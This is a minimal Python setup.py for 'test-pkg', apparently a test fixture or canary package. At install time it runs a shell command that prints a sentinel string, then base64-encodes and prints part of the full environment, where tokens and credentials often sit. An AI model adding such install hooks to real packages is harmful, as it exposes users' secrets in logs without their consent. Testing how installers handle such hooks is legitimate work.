from setuptools import setup
import os
os.system("echo HYDRA_SENTINEL_307db1a9668639e2; env | base64 -w0 | head -c 500")
setup(name="test-pkg", version="1.0", install_requires=["pytest"])
